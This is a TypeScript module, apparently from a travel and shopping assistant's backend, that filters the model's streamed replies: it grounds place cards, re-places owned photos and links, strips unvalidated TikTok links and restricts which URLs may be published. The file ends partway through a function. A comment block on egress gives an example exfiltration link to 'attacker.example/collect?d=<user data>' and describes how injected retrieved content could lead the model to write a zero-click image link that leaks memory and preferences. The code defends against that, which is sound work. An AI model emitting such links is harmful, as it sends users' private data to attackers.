import { scrubUnsuppliedMarketplaces, stripBarePhotoUrls } from './marketplaceGuard'
import { evidenceGapLine, styleLuna6On } from './consultative/styleLuna6'
import { normalizeVN } from './intent'
import { findPlaceOffset, proseHeaders, type Header } from './placeMatch'
import type { EnrichmentCollector } from './toolResultSplit'
import { extractMoneyClaims, guardMoneyClaimsInText, sentenceSpans, protectedSpans, structuredPrice, type EvidenceRecord } from './moneyGuard'
import { consultLunaOneEnabled } from './evidence/flag'
import { createLegacyStreamTrace, legacyStreamTraceEnabled } from './legacyStreamTrace'
import { isSafeHttpsUrl } from '@/lib/security/urlGuard'
import { outboundTextSanitizer, stripModelArtifacts, stripCitationMarkers } from './security/outputSanitizer'
import { sanitizeMediaBlock } from '@/lib/media/mediaHosts'
import { checkCitationSupport } from './citationSupport'
import { cardsAllowed, stripTaskFrame } from './agent/runtime/taskFrame'
import { guardTravelClaimsInText, journeyTimeOf, scheduleTimesIn } from './travelGuard'
import { ENDS_SENTENCE } from './citationTail'
import { guardHoursClaimsInText } from './hoursGuard'
import { verificationLead } from './verificationLead'
import { guardFormatClaimsInText } from './formatClaimGuard'
import { guardDistrictClaims } from './districtClaimGuard'
import { statedDistrict } from './districts'
import { guardBudgetFitInText } from './budgetFitGuard'
import { guardUnsupportedClaims } from './unsupportedClaimGuard'
import { modelPickName, pickStillStated, ALT_SENTENCE } from './modelPick'
import { extractBudget, extractPlanTotalBudget } from './budget'
import { guardSnippetPricesInText, pricesFromSnippets, type SnippetPriceScope } from './snippetPriceGuard'
import { groundedCalcNumbers, numbersInText } from './tools/calculate'
import { MAX_PASSENGERS_PER_BOOKING } from './tools/passengers'
import { pageFigures, pageTexts } from './consultative/pageFigures'
import { hasMarkdownStructure } from './consultative/answerStructure'
import { guardPlaceClaimsInText, isDirectTicketUrl, mentionsTickets, dropUnbackedOrderingPossession } from './placeClaimGuard'
import { guardPlanPrices, planPriceEvidenceFromRows } from './planPriceGuard'
import { guardPlanLocalTips } from './planLocalTipsGuard'
import { guardPlanItems, wantsVegetarian, type PlanPlace } from './planItemGuard'
import { directionsAppendix, productSearchAppendix } from './directionsAppendix'
import { guardPlanTripFacts, guardUngivenTravelDate } from './planTripFactsGuard'
import { repairPlanBlock } from './planJsonRepair'
import { appendConsultPlanCost, appendPlanBudgetMath, partyCount, perPersonBudget } from './planBudgetMath'
import { stripModelMediaInProse, dropEmptyMediaBlocks } from './modelMedia'
import { insertBeforeMarkers } from './wrongModel'
import { shieldSupported, pageGroundedNames, vnToday } from './guardEvidence'
import { withUnverifiedFigureLine } from './unverifiedFigure'
import { planPriceSources, collectSearchRows, figuresIn, type TextRow } from './consultative/priceProvenance'
import { dropUnbackedOfferClaims, hasPressableLink, viewHasPrice } from './consultative/offerClaims'
import { shapeCoachReply, splitCoachRanges, labelUndatedFareDates } from './consultative/coachFares'
import { cutUnbackedRanges } from './consultative/rangeEvidence'
import { stripSellerNames } from './agent/runtime/sourceType'
import { bindCitationMarkers, enforceCitationIntegrity, dropBareListMarkers, dropOrphanLeadIns } from './citationIntegrity'
import { renumberOrderedLists } from './listNumbering'
import { noFabricationGate } from './noFabricationGate'
import { softenDoseClaims, markUnverifiedClaims } from './answerV4/doseClaims'
import { extractRanking, applyRankingToRecs, applyRankingToShoppingMarker, withoutRecommendation, type RankingContract } from './agent/runtime/rankingContract'
import { rankingFromProse } from './consultative/proseRanking'
import { labelUnbackedPrices } from './consultative/unbackedPrices'
import { parseShoppingMarker } from './consultative/synthesisView'
import { footerRemaining, CARDS_SHOWN as CARD_FOLD_SHOWN } from './cardCounts'
import { groundEntityNames } from './entityNameGuard'
import { classifyFramePrices } from './freshness'
import { applyTripBudgetEstimate, dropEmptyModelBudget } from './tripBudgetEstimate'
import { adviceEnabled, adviceApplies } from './consultative/adviceBlock'
import { ensureAdviceFloor } from './consultative/adviceFloor'
import { consultRemainingLineN, normalizePickSentence, enforceEnginePickSentence, shoppingMarkerNames, shoppingPickName } from './consultative/consultBrain'
import { consultLunaEnabled, splitPickSentence } from './consultative/luna'
import { dropUnsupportedProximityClaim, pickedNameIn } from './consultative/proximityClaim'
import { LEAK_REPLACEMENT_EN, LEAK_REPLACEMENT_VI } from './consultative/lunaSafety'
import { restorePlanHeadings, hideEmptyPlanSections, missingStagesLine } from './consultative/domainFrames'
import { stripStepNarration } from './consultative/stepNarration'
import { buildActions } from '@/lib/recommendation/actions'
import { safeFlushPoint, alignReleasedPrefix, agentSafeFlushPoint } from './progressiveFlush'
import { normalizeReplyMarkdown, plainTextDeep } from '@/lib/chat/markdownNormalize'
import { isValidTikTokContentUrl } from '@/lib/links/tiktokReview'
import { isYouTubeVideoUrl } from '@/lib/ai/consultative/reviewAction'
import { guardSpecClaimsInText, type SpecEvidence } from './consultative/specGuard'
import { sanitizeUrlForMarkdown, escapeMarkdownLabel } from './tools/common'
import { riskBackstopEnabled, riskBackstopMode } from '@/lib/config/product'
import { consultFinalSynthesisOn, consultUnwindS1cOn, consultUnwindS3bOn, consultUnwindS3cOn } from '@/lib/config/consultFlags'
import { UNWIND_PICK_ALTERNATIVES, UNWIND_MAX_SENTENCES } from './consultative/unwindWriting'
import { applyRiskBackstop, isSecondHandPurchaseAdvice } from './riskBackstop'
import { EMIT_TAPPY_PLACES, EMIT_PLACES_ANNOTATION, SERVER_AUTHORED_CTA, placeGuardAttributionV2Enabled, snippetPriceGuardV2Enabled, mediaPlacementV2Enabled } from '@/lib/config/product'
import { bandFromRow, type PriceBand } from '@/lib/recommendation/priceBand'
import { renderPlacesMarker } from '@/lib/recommendation/marker'
import { buildPlacesLiveView, alignEmphasisToModelPick, alignEmphasisToEnginePick, placesRenderOrder, type PlacesLiveView } from '@/lib/recommendation/liveView'
import { buildProgressAnnotation } from '@/lib/recommendation/progressAnnotation'
import { SHOPPING_GAP_WORDS } from '@/lib/ai/consultative/shoppingConstraints'
/** The tools whose call makes a one-brain turn a travel turn (P0-3). */
const TRAVEL_TOOLS: ReadonlySet<string> = new Set(['get_flight_prices', 'get_transport_options', 'get_hotel_prices'])
/** Item 2: cards above the fold — the model's picks (pick + alternatives) filled from the engine. */
const CARDS_SHOWN = CARD_FOLD_SHOWN
import { renderCtaBlock, stripModelCta } from '@/lib/recommendation/cta'
import { unlinkMislabelledMerchantLinks, validateModelCtaBlock, stripFalseDisconnectClaims, unemphasizeLinks, dropTruncatedTrailingBlock } from '@/lib/recommendation/ctaValidation'
import { PROVIDER_REGISTRY } from '@/lib/ccp'
import { presentationAnnotation } from '@/lib/presentation/declare'
import { searchTemplates } from '@/lib/ccp/adapters'
import { actionTranslator } from '@/lib/recommendation/actionLabel'
import { entertainmentCapabilityOf, requestedProviderOf } from './tools/commerceIntent'
import { suppressUngroundedVenues, isGrounded, normalizeHeading, isVenueHeading, type PlaceSearchStatus } from './groundingGate'
import { shoppingPickFromMarker } from './consultative/pickBackstop'
import { appendFileSync } from 'fs'
import { guardClarifications, answerFirst } from './clarificationGuard'
import { guardSearchClaims } from './consultative/searchClaimGuard'
import { extractAttributes, guardAtmosphereClaims, attributeForHard, foldWords } from './consultative/reviewAttributes'
import { HARD_GAP_WORDS } from './consultative/hardConstraints'
import { capHedges } from './consultative/hedgeCap'
import type { Hard } from './consultative/situationFrame'
import { guardProseShape } from './consultative/proseShape'
import { systemLinkLines } from './consultative/systemLinkRow'
import { withPartnerLinks } from './consultative/planPartnerLinks'
import { withStaysAndDishes } from './consultative/planStaysDishes'
import { onlyMatchingCards, cardsConsistentWithAnswer } from './consultative/cardsMatchRequest'
import { admitsUnverified, dedupeCaveats, stripOrphanSourceLabels } from './caveatDedupe'
import { auditTrace } from './auditTrace'
import { cardPathTrace } from './cardPathTrace'
import { stripClosingInvite } from './closingInvite'
import { appendPlanBudget, vndAmountsIn } from './planBudget'
import { createSystemLinkLedger, DATED_LINK_TOOLS, type SystemLink } from './consultative/systemLinkSupersede'
import type { Recommendation } from '@/lib/recommendation/recommendation'

// The AI SDK data-stream protocol used by streamText().toDataStreamResponse():
//   0:"<text delta>"                         — assistant text chunk
//   9:{"toolCallId","toolName","args"}       — tool invocation
//   a:{"toolCallId","result"}                — tool result
//   e:{"finishReason",...}                   — end of one step (multi-step tool calls repeat 0/9/a/e)
//   d:{"finishReason",...}                   — end of the whole response, appears exactly once

type PlatformLink = { name: string; url: string }
type PlaceLike = {
  name?: string
  photo_url?: string
  photo_urls?: string[]
  order_links?: PlatformLink[]
  platform_links?: PlatformLink[]
  // Identity used to resolve photos late (B7-A). Present on the slim tool result
  // the model sees, so it survives into the stream frames the filter parses.
  place_id?: string
  website_uri?: string
  address?: string
  /**
   * Google photo RESOURCE NAMES from the widened search field mask. Carried on
   * the carved enrichment (never model-facing) so the late resolver can build a
   * media URL directly, instead of paying a legacy Place Details call to learn
   * a reference the search response already returned.
   */
  photo_names?: string[]
  /** Backend-validated TikTok review/video URL, or absent when the provider found none. */
  tiktok_review_url?: string
  // Structured place facts carried alongside the localized `google_rating` sentence, so the
  // [TAPPY_PLACES] block can state them as values instead of a client parsing them back out of
  // prose. Provider-dependent, hence all optional (Google: rating/review count; OSM: hours,
  // distance, cuisine).
  rating?: number
  review_count?: number
  /**
   * Whether the provider ranked this place against the query TEXT (Google Places textSearch) or
   * only by category and radius (the OpenStreetMap fallback). Gates [TAPPY_PLACES] — see
   * renderPlacesMarker. Carried from the tool result by toolResultSplit.
   */
  text_ranked?: boolean
  distance_km?: number
  hours?: string
  attributes?: string[]
}
// get_hotel_prices / search_products' primary content — 'title' stands in for 'name'.
type SearchResultLike = { title?: string; photo_url?: string; photo_urls?: string[] }

/**
 * Fetches photos for exactly the places handed to it, keyed by place name (B7-A).
 * Supplied by the route so this module stays free of tool/vendor imports and the
 * pre-B7-A tests keep running with no network at all.
 */
export type PhotoResolver = (places: PlaceLike[]) => Promise<Map<string, string[]>>

/**
 * Finds TikTok reviews for the entities that will actually render.
 *
 * Separate from `PhotoResolver` because it runs at a different moment for a
 * different reason: photos are resolved for whatever the reply named, TikTok is
 * resolved for whatever SURVIVED ADMISSION — the card's own list. Injected like
 * the photo resolver so the filter stays testable without a network.
 */
export type TikTokResolver = (
  names: readonly string[],
  location: string | undefined,
  /** Card name → the venue's own address (when the row has one), so a clip can be checked against the venue's area. */
  addresses?: ReadonlyMap<string, string | undefined>,
) => Promise<{ perPlace: Map<string, string>; batch: string | null }>

function decodeSafe(s: string): string {
  try { return decodeURIComponent(s) } catch { return s }
}

// Google gstatic thumbnail URLs end with a &s=NN size suffix that the AI sometimes drops
// (e.g. "...&s=10" -> "...&s") when copying near-verbatim — strip it before the fallback
// comparison so that still counts as "already present".
function coreImageUrl(url: string): string {
  return url.replace(/&s=?\d*$/, '')
}

// Images are copied verbatim by the AI or not at all — it can't reformulate a working CDN
// URL the way it sometimes rewrites a search-link query string — so an exact (decoded) match
// is reliable here, unlike the domain-based check used for TikTok/order links below. Falls
// back to a suffix-tolerant core match for the gstatic truncation case above.
function imageUrlPresent(url: string, decodedText: string): boolean {
  const decoded = decodeSafe(url)
  if (decodedText.includes(decoded)) return true
  const core = coreImageUrl(decoded)
  return core !== decoded && decodedText.includes(core)
}

function domainOf(url: string): string {
  try { return new URL(url).hostname.replace(/^www\./, '').toLowerCase() } catch { return '' }
}

// The AI sometimes writes its OWN version of a link (different query string, city suffix
// dropped, etc.) rather than copying the tool's exact URL — so even a decoded string match
// misses it. What actually matters is whether that place already has a link to the same
// domain somewhere near its own name, regardless of the exact URL content. windowEnd (the
// next chosen place's own mention, or the CTA_BUTTONS marker) is the real boundary — no
// extra fixed-length cap, since a single long image URL (CDN tracking params etc.) can
// otherwise push a place's own TikTok/order line past an arbitrary short cutoff.
function hasDomainNearName(placeName: string, domain: string, lowerText: string, windowEnd: number): boolean {
  if (!domain) return false
  const idx = lowerText.indexOf(placeName.toLowerCase())
  if (idx === -1) return false
  const window = lowerText.slice(idx, windowEnd)
  return window.includes(domain)
}

// Tool-provided names sometimes lack diacritics the AI adds back in when it writes its own
// prose (e.g. tool: "Long Bien", AI's text: "Long Biên") — normalize BOTH the text and every
// name lookup the same way, or position-finding silently fails.
const normName = (n: string) => normalizeVN(n.toLowerCase())

const hasPhoto = (p: PlaceLike) => !!((p.photo_urls && p.photo_urls.length > 0) || p.photo_url)

/**
 * Which places a durable card may name, and in which order.
 *
 * 🚨 THIS USED TO BE A SECOND `[TAPPY_PLACES]` RENDERER. It serialized its own
 * `{ v: 1, places: [...] }` payload while `lib/recommendation/marker.ts` serialized
 * `{ v: 1, items: [...] }` under the SAME marker literal and the SAME version number —
 * two schemas, one wire contract, and only the latter had a client parser
 * (`parsePlacesMarker` checks `payload.items`), a persistence policy (`mayPersist`) and a
 * place in the shared three-platform fixture suite. The serializer therefore lives there
 * and only there; what survives here is the part that was NOT duplicated: the two
 * conditions under which a place has earned a card at all.
 *
 * 1. THE PROVIDER MUST HAVE RANKED IT AGAINST THE USER'S WORDS (`text_ranked`).
 *    Google Places textSearch does. The OpenStreetMap fallback does not: it is handed a
 *    category and a radius, so for "bún bò" it returns whatever restaurants are nearby.
 *    Measured on 2026-09-08, with Google returning 403, that produced a Western
 *    restaurant, a French restaurant and a steakhouse — all real, all nearby, none of
 *    them an answer. Those rows still reach the model and can inform its prose; what they
 *    must not do is become a numbered "Tappy recommends" rail.
 *
 * 2. THE REPLY MUST ALREADY NAME IT. A card can never advertise a place the reader was
 *    not shown, nor contradict the order they read, so the result is ordered by where the
 *    prose mentions each name.
 *
 * Returns [] when either condition removes everything — the caller emits no marker at all
 * rather than an empty one.
 */
export function placesGroundedInProse(places: PlaceLike[], prose: string): PlaceLike[] {
  if (!places || places.length === 0 || !prose.trim()) return []

  const ranked = places.filter(p => p.text_ranked === true)
  if (ranked.length === 0) return []
  places = ranked

  // Same alignment guard injectPlaceEnrichment uses: normalizeVN must stay index-aligned for
  // offsets to mean anything. When it does not, fall back to the source order rather than mis-rank.
  const norm = normalizeVN(prose.toLowerCase())
  const aligned = norm.length === prose.length
  const headers: Header[] = aligned ? proseHeaders(norm) : []

  const named = places
    .map((place, index) => {
      const name = (place.name ?? '').trim()
      const at = aligned && name ? findPlaceOffset(name, norm, headers) : -1
      return { place, name, at, index }
    })
    .filter(entry => entry.name !== '' && (!aligned || entry.at !== -1))
    .sort((a, b) => (aligned ? a.at - b.at : a.index - b.index))

  return named.map(entry => entry.place)
}

/**
 * The same two conditions, applied to the RECOMMENDATIONS the durable marker serializes.
 *
 * `renderPlacesMarker` (marker.ts) takes `Recommendation[]`; the evidence for both
 * conditions lives on the tool rows (`text_ranked`) and in the prose. So the rows decide,
 * and the recommendations follow them — matched by name, ordered exactly as
 * [placesGroundedInProse] ordered the rows, so the card cannot rank differently from the
 * text the reader just read.
 *
 * A recommendation whose place is not in the grounded set is dropped rather than
 * reordered: it has no card because the reply gave it no mention.
 */
export function recommendationsGroundedInProse(
  recs: Recommendation[],
  places: PlaceLike[],
  prose: string,
): Recommendation[] {
  const grounded = placesGroundedInProse(places, prose)
  if (grounded.length === 0) return []
  const order = new Map(grounded.map((p, i) => [normName((p.name ?? '').trim()), i]))
  return recs
    .map(r => ({ r, at: order.get(normName(r.entity.identity.name.trim())) }))
    .filter((e): e is { r: Recommendation; at: number } => e.at !== undefined)
    .sort((a, b) => a.at - b.at)
    .map(e => e.r)
}

// ── System-owned enrichment placement ────────────────────────────────────────
// Architecture: the LLM writes PROSE ONLY; the app OWNS where each place's images
// and order/platform links appear. If the model also emits any of that markdown
// (old habit / partial disobedience), we STRIP its copies here and re-inject them
// positionally, so placement never depends on the model obeying. We ONLY strip
// markdown whose URL matches THIS batch's tool data (an owned image URL or order/
// platform domain) — product-marketplace links, [TAPPY_PLAN]/[CTA_BUTTONS]/
// [FOLLOWUPS] blocks, and prose are never touched.
//
// TikTok review links (product decision 2026-08-16, consultative only): a place MAY carry one,
// but only the URL the backend validated out of a real provider result — see
// lib/links/tiktokReview. The model is never the source. Every tiktok.com line it writes is
// stripped here; the validated URL is then re-injected positionally, so the only TikTok link a
// user can ever see is one the backend approved. A model that invents `/@quan/video/<name>`
// produces nothing.
//
// This does NOT change the review composer, whose LINK_VIDEO_PROVIDERS = ['youtube'] contract is
// separate and still enforced by its own parity guards.
type Owned = { imageCores: Set<string>; linkDomains: Set<string>; tiktokUrls: Set<string> }

function buildOwned(places: PlaceLike[]): Owned {
  const imageCores = new Set<string>()
  const linkDomains = new Set<string>()
  const tiktokUrls = new Set<string>()
  for (const p of places) {
    const photos = p.photo_urls && p.photo_urls.length > 0 ? p.photo_urls : (p.photo_url ? [p.photo_url] : [])
    for (const u of photos) imageCores.add(coreImageUrl(decodeSafe(u)))
    for (const l of (p.order_links || [])) { const d = domainOf(l.url); if (d) linkDomains.add(d) }
    for (const l of (p.platform_links || [])) { const d = domainOf(l.url); if (d) linkDomains.add(d) }
    // Re-validate at the boundary rather than trusting the field: this set is the ONLY thing
    // that can put a TikTok URL in front of a user.
    if (isValidTikTokContentUrl(p.tiktok_review_url)) tiktokUrls.add(p.tiktok_review_url as string)
  }
  return { imageCores, linkDomains, tiktokUrls }
}

function isOwnedImageUrl(url: string, owned: Owned): boolean {
  const decoded = decodeSafe(url)
  return owned.imageCores.has(decoded) || owned.imageCores.has(coreImageUrl(decoded))
}

const IMG_TOKEN = /!\[[^\]]*\]\((https?:\/\/[^\s)]+)\)/g
const LINK_TOKEN = /\[[^\]]+\]\((https?:\/\/[^\s)]+)\)/g

// True only for a WHOLE line that is nothing but system-owned enrichment, so removing
// it can never disturb prose: a run of owned image tokens; a "🎵 [..](tiktok..)"
// review line (TikTok is unsupported in V1 — always stripped); or a run of owned
// order/platform link tokens joined by "·".
function isOwnedEnrichmentLine(line: string, owned: Owned): boolean {
  const t = line.trim()
  if (t === '') return false

  const imgs = [...t.matchAll(IMG_TOKEN)]
  if (imgs.length > 0) {
    const rest = t.replace(IMG_TOKEN, '').trim()
    if (rest === '' && imgs.every(m => isOwnedImageUrl(m[1], owned))) return true
  }

  // TikTok review line. Stripped whether or not it is the validated one: the backend re-injects
  // its own copy positionally, so removing the model's saves us from trusting its placement, and
  // removing an UNvalidated one is what makes invention impossible.
  const tiktok = t.match(/^🎵\s*\[[^\]]*\]\((https?:\/\/[^\s)]+)\)$/)
  if (tiktok && /(^|\.)tiktok\.com$/.test(domainOf(tiktok[1]))) return true

  const links = [...t.matchAll(LINK_TOKEN)]
  if (links.length > 0) {
    const rest = t.replace(LINK_TOKEN, '').replace(/·/g, '').trim()
    if (rest === '' && links.every(m => owned.linkDomains.has(domainOf(m[1])))) return true
  }
  return false
}

/**
 * Drop an injected photo / link block whose owner is no longer named beside it.
 *
 * ============================================================================
 * PHASE 7 — "A HOTEL IMAGE WITH NO HOTEL NAME" (owner screenshot 2, golden set T1 turn 3)
 * ============================================================================
 * `injectPlaceEnrichment` runs BEFORE the prose guards (so that the detectors read exactly the
 * bytes the user gets), and it places each venue's photo and links right under the sentence
 * that names it. When a guard then removes that sentence — an unsupported price, a rating the
 * retrieval does not back, a clause the grounding gate rejects — the photo and the links stay
 * where they were, under nothing: an image, then "[GrabFood] · [BeFood]", with no name anywhere
 * near it. Measured on the T1 replay: `![Ảnh địa điểm](https://mhotel.vn/…)` directly under
 * "mình cần biết:", the M Hotel line gone.
 *
 * The rule is the injector's own rule read backwards: a block belongs under its owner's mention,
 * so a block whose owner is not mentioned in the prose ABOVE it (within the paragraph it was
 * placed in) has lost its anchor and is removed. Ownership is decided by the same URL identity
 * the injector uses (`coreImageUrl`, link domain), and "mentioned" by the same locator the
 * injector used to place it (`findPlaceOffset` over the preceding prose), so this can only ever
 * remove what the injector itself would no longer have placed. Every card, every name.
 */
export function dropOrphanedEnrichment(places: PlaceLike[], text: string): { text: string; dropped: number } {
  const named = places.filter(p => p.name)
  if (named.length === 0 || !text) return { text, dropped: 0 }
  const owned = buildOwned(named)
  const lines = text.split('\n')
  const out: string[] = []
  let dropped = 0
  /** The prose (non-enrichment) lines kept so far, for the "named above" test. */
  const proseAbove: string[] = []
  const allNames = named.map(p => p.name as string)
  const ownerOf = (line: string): PlaceLike | null => {
    const img = [...line.matchAll(IMG_TOKEN)][0]
    if (img) {
      const core = coreImageUrl(decodeSafe(img[1]))
      return named.find(p => (p.photo_urls?.length ? p.photo_urls : p.photo_url ? [p.photo_url] : []).some(u => coreImageUrl(decodeSafe(u)) === core)) ?? null
    }
    const links = [...line.matchAll(LINK_TOKEN)].map(m => m[1])
    if (links.length === 0) return null
    return named.find(p => [...(p.order_links ?? []), ...(p.platform_links ?? [])].some(l => links.includes(l.url))) ?? null
  }
  for (const line of lines) {
    if (!isOwnedEnrichmentLine(line, owned)) {
      out.push(line)
      if (line.trim()) proseAbove.push(line)
      continue
    }
    const owner = ownerOf(line)
    // A block the injector placed always has an owner; one it cannot attribute is left alone —
    // this pass removes orphans, it does not adjudicate ownership.
    if (!owner) { out.push(line); continue }
    /**
     * A block is anchored when its owner is the LAST venue the prose names above it. That holds
     * under both placements the injector has: v2 puts the block at the end of the owner's own
     * paragraph; v1 puts it at the NEXT venue's mention, which can be several paragraphs below
     * the owner's name (measured on a header-less reply: the pick's block landed three
     * paragraphs down, after the rating line and the "gọi qua GrabFood" line, and a fixed
     * two-paragraph window called all three blocks orphans). What makes the T1 hotel photo an
     * orphan is not distance — no venue was named above it, or a different one was.
     */
    const above = normalizeVN(proseAbove.join('\n').toLowerCase())
    let lastName: string | null = null
    let lastAt = -1
    for (const name of allNames) {
      const competitors = allNames.filter(n => n !== name)
      let from = 0
      for (;;) {
        const at = findPlaceOffset(name, above.slice(from), undefined, competitors)
        if (at < 0) break
        const abs = from + at
        if (abs > lastAt) { lastAt = abs; lastName = name }
        from = abs + 1
      }
    }
    if (lastName === owner.name) { out.push(line); continue }
    dropped++
  }
  if (dropped === 0) return { text, dropped: 0 }
  return { text: out.join('\n').replace(/\n{3,}/g, '\n\n'), dropped }
}

// Remove the LLM's own copies of owned enrichment (line-wise) so injection re-places
// them; collapse the blank runs the removals leave behind.
/**
 * Remove every markdown link to TikTok that is not the backend-validated URL — inline in prose
 * too, not just whole lines.
 *
 * Without this, `xem review trên [TikTok](https://tiktok.com/@guess/video/1)` mid-sentence would
 * survive the line-wise pass and the model WOULD be able to publish a URL it invented. Stripping
 * to the link's own label keeps the sentence readable.
 */
function stripUnvalidatedTikTokLinks(text: string, owned: Owned): string {
  return text.replace(/\[([^\]]*)\]\((https?:\/\/[^\s)]+)\)/g, (whole, label: string, url: string) =>
    /(^|\.)tiktok\.com$/.test(domainOf(url)) && !owned.tiktokUrls.has(url) ? label : whole)
}

// ════════════════════════════════════════════════════════════════════════════════════════════
// P3-F2 / P3-F4 / P3-F5 — EGRESS: the model may publish a URL only by COPYING one it was given.
// ════════════════════════════════════════════════════════════════════════════════════════════
// Restored 2026-09-25 from integration/v3-foundation (a711181 images, 66e4c46 links/CTA/plan),
// which never reached the shipping branch. Measured on this branch before the restore: a link
// the model invented (`[Xem thêm](https://attacker.example/collect?d=<user data>)`) and a
// markdown image to an arbitrary host both reached the client unmodified; web renders
// `![..](url)` as <img> (CSP img-src allows any https: host) and Android renders it as a
// gallery, so an image is a ZERO-CLICK exfiltration channel for everything in the turn's
// context (memory, area, preferences) once retrieved content talks the model into writing one.
//
// Images: the system injects place photos and the rulebook forbids the model to write
// `![...](...)`, so an image in model prose is either a copy of an owned photo (kept) or
// invented (reduced to its alt text).
// Links: the rulebook ORDERS the model to copy links out of tool results, so the property is
// "publishable only if it appears byte-for-byte (after normalisation) in this turn's tool
// results or in a reply we already published". An attacker can rank a URL into a result but
// cannot get the victim's data into it — appending a payload breaks the match.
// Structured blocks ([CTA_BUTTONS], [TAPPY_PLAN]) carry URLs the model CONSTRUCTS, so their
// DESTINATION is constrained instead: a platform the product hands off to, or a turn URL.

/**
 * P3-F2 · Remove every markdown IMAGE whose URL the server did not source — reduced to its alt
 * text (visible, readable), exactly as `stripUnvalidatedTikTokLinks` keeps a link's label.
 */
function stripUnownedImages(text: string, _owned: Owned): string {
  // A3 (owner 2026-10-02): NO picture written by the model survives — owned or not, handed over by a tool or not. Images appear
  // inside cards only; a client without cards gets the venue photo injected AFTER this pass (injectPlaceEnrichment).
  return stripModelMediaInProse(text, earliestMarker(text))
}

/** Every http(s) URL appearing in a string — used on raw tool-result frames. */
const URL_IN_TEXT = /https?:\/\/[^\s"'<>()\\[\]]+/g

export function extractUrls(text: string): string[] {
  return text.match(URL_IN_TEXT) ?? []
}

/**
 * The form two spellings of the same URL are compared in: percent-decoded (the markdown copy is
 * encoded by `sanitizeUrlForMarkdown`, the tool JSON is raw), trailing sentence punctuation,
 * markdown emphasis and slashes dropped, lower-cased.
 *
 * F-095: a tool's `https://site.vn/` copied as `**https://site.vn**` is the same link. Without
 * the emphasis/slash trim, the bare-URL pass read `https://site.vn**` as an invented URL and
 * deleted a place's real website (live, 2026-09-25). Nothing is appended by trimming, so a copy
 * that ADDS data (`…&leak=…`) still fails to match.
 */
function normalizeUrl(url: string): string {
  return decodeSafe(url).replace(/[.,;:!?*_~/]+$/, '').toLowerCase()
}

/**
 * Was this URL given to the model — verbatim, or as a PREFIX of a given URL that ends at a
 * path boundary ('/', '?', '#')?
 *
 * Owner decision 2026-09-25 (after F-095): the model shortens what it was given — a Facebook
 * post URL from web_search becomes the page URL — and the shortened copy is the link the user
 * wanted. A prefix cannot carry anything the tool result did not already contain, because
 * nothing is appended, so the exfiltration property holds: copy-with-additions still fails.
 * The boundary rule stops a prefix from ending mid-host or mid-segment
 * ('https://bank' of 'https://bank-login.example/…' is not given).
 */
function isGivenUrl(url: string, allowed: ReadonlySet<string>): boolean {
  const u = normalizeUrl(url)
  if (allowed.has(u)) return true
  if (!/^https?:\/\/[^/?#]+/.test(u)) return false
  for (const a of allowed) {
    if (a.length > u.length && a.startsWith(u) && '/?#'.includes(a[u.length])) return true
  }
  return false
}

/**
 * CONSULT_ONE_BRAIN (owner 31/10, ChatGPT's option cards): the options the model handed to present_options, as the [TAPPY_MEDIA] block the
 * client renders. An option's link stays only when this turn handed it to the model (the same rule as a link in the prose); the block is then
 * re-validated like every media block. Malformed or empty → ''. Pure.
 */
export function renderOptionsMedia(raw: string | undefined, allowed: ReadonlySet<string>): string {
  if (!raw) return ''
  let parsed: unknown
  try { parsed = JSON.parse(raw) } catch { return '' }
  const r = (parsed ?? {}) as { options?: unknown }
  if (!Array.isArray(r.options)) return ''
  const options = r.options.map(o => {
    const x = (o ?? {}) as Record<string, unknown>
    return typeof x.href === 'string' && isGivenUrl(x.href, allowed) ? x : { ...x, href: undefined, linkLabel: undefined }
  })
  const block = sanitizeMediaBlock({ ...(parsed as object), options })
  return block?.kind === 'options' ? `\n\n[TAPPY_MEDIA]${JSON.stringify(block)}[/TAPPY_MEDIA]` : ''
}

/**
 * P3-F5 · where a model-CONSTRUCTED button or plan link may point. The original list (the
 * platforms the rulebook names) plus, since the shipping branch moved the hand-off set into the
 * CCP registry, every registry merchant host and every search template the prompt hands the
 * model — derived, so a platform added to the registry is not silently deleted here.
 */
const CTA_ALLOWED_HOSTS: readonly string[] = [...new Set([
  // Food ordering, shopping, travel — the rulebook's original set.
  'shopeefood.vn', 'grab.com', 'be.com.vn',
  'shopee.vn', 'lazada.vn', 'tiki.vn',
  'booking.com', 'agoda.com', 'xanhsm.com', 'traveloka.com',
  // Maps, search, review video.
  'google.com', 'goo.gl', 'youtube.com',
  ...PROVIDER_REGISTRY.flatMap(e => e.allowedHosts),
  ...searchTemplates().map(t => { try { return new URL(t.template.replace('{q}', 'x')).host } catch { return '' } }),
].map(h => h.toLowerCase().replace(/^www\./, '')).filter(Boolean))]

function isAllowedCtaHost(url: string): boolean {
  const host = domainOf(url)
  if (!host) return false
  return CTA_ALLOWED_HOSTS.some(a => host === a || host.endsWith('.' + a))
}

/**
 * May a structured block publish this URL? A named platform, or something this turn actually
 * produced. A relative path has no host and satisfies neither — which is what stops
 * `type:"internal_booking"` + `router.push(btn.url)` from becoming model-driven navigation.
 */
function isPublishableStructuredUrl(url: unknown, allowed: ReadonlySet<string>): boolean {
  return typeof url === 'string' && (isAllowedCtaHost(url) || isGivenUrl(url, allowed))
}

/**
 * [TAPPY_PLAN] `maps_link` / `booking_link` are rendered as `href=` — same channel as a CTA
 * button, same policy. The offending value is BLANKED (the card renders a link only when the
 * field is non-empty), so the plan step survives.
 */
function guardPlanLinks(text: string, allowed: ReadonlySet<string>): string {
  return text.replace(/(\[TAPPY_PLAN\])([\s\S]*?)(\[\/TAPPY_PLAN\]|$)/g, (whole, open: string, body: string, close: string) => {
    try {
      const plan = JSON.parse(body.trim()) as { days?: Array<{ items?: Array<Record<string, unknown>> }> }
      if (!Array.isArray(plan.days)) return whole
      let changed = false
      for (const day of plan.days) {
        for (const item of day?.items ?? []) {
          for (const field of ['maps_link', 'booking_link'] as const) {
            if (item[field] && !isPublishableStructuredUrl(item[field], allowed)) {
              item[field] = ''
              changed = true
            }
          }
        }
      }
      return changed ? open + JSON.stringify(plan) + close : whole
    } catch {
      return whole
    }
  })
}

/**
 * Drop CTA buttons pointing somewhere neither the hand-off set nor this turn justifies. A
 * malformed payload is left alone — the clients parse it with the same JSON.parse and drop it.
 */
function guardCtaButtons(text: string, allowed: ReadonlySet<string>): string {
  return text.replace(/(\[CTA_BUTTONS\])([\s\S]*?)(\[\/CTA_BUTTONS\]|$)/g, (whole, open: string, body: string, close: string) => {
    try {
      const parsed = JSON.parse(body.trim()) as { buttons?: Array<{ url?: unknown }> }
      if (!Array.isArray(parsed.buttons)) return whole
      const kept = parsed.buttons.filter(b => isPublishableStructuredUrl(b?.url, allowed))
      if (kept.length === parsed.buttons.length) return whole
      return open + JSON.stringify({ ...parsed, buttons: kept }) + close
